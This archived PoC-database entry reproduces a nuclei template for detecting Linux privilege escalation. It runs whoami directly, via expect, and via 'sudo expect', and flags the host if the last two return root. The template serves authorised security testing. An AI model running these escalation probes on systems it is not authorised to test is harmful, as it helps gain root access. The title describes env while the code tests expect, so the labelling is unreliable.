---
title: 'privesc-env: env - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: env
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-env.yaml
biupoc_url: https://poc.biu.life/ti/LgsQmutsUt19B0hIMHJ4QGciuDqCXbOvokWT9UBBdUYS9cvsz6bm523pL126pgL8w5NZ6_9ZLXK3ekYB
references:
- https://gtfobins.org/gtfobins/env/
- https://amanisher.medium.com/linux-privilege-escalation-with-sudo-environmental-variables-41ed7ad72958
- https://github.com/gurkylee/Linux-Privilege-Escalation-Basics
- https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/sudo-privilege-escalation-by-overriding-shared-library
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://medium.com/@amaraltohami30/suid-environmental-variable-privilege-escalation-linux-priv-esc-a3bfc44eeb14
- https://notes.cavementech.com/pentesting-quick-reference/privilege-escalation/linux-priv-esc
---

# privesc-env: env - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LgsQmutsUt19B0hIMHJ4QGciuDqCXbOvokWT9UBBdUYS9cvsz6bm523pL126pgL8w5NZ6_9ZLXK3ekYB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：env
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

In Linux, the env command is used to display or modify the environment variables for a command. It can be used to set environment variables for a specific command or to print the current environment variables.

## PoC

```yaml
id: privesc-env

info:
  name: env - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    In Linux, the env command is used to display or modify the environment variables for a command. It can be used to set environment variables for a specific command or to print the current environment variables.
  reference:
    - https://gtfobins.github.io/gtfobins/env/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,env,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      expect -c 'spawn whoami;interact'

  - engine:
      - sh
      - bash
    source: |
      sudo expect -c 'spawn whoami;interact'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a0047304502206d1cdcc0363b8a0ae09b4c8700fe32428347e021f647cc2265d38ccfd18a8c5b022100ce43bffa746fcee42e11f4eb7f751e43184859dd3fd1e102e7779bef9a6fae4c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-env-env-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-env-env-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-env.yaml
- https://gtfobins.org/gtfobins/env/
- https://amanisher.medium.com/linux-privilege-escalation-with-sudo-environmental-variables-41ed7ad72958
- https://github.com/gurkylee/Linux-Privilege-Escalation-Basics
- https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/sudo-privilege-escalation-by-overriding-shared-library
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://medium.com/@amaraltohami30/suid-environmental-variable-privilege-escalation-linux-priv-esc-a3bfc44eeb14
- https://notes.cavementech.com/pentesting-quick-reference/privilege-escalation/linux-priv-esc
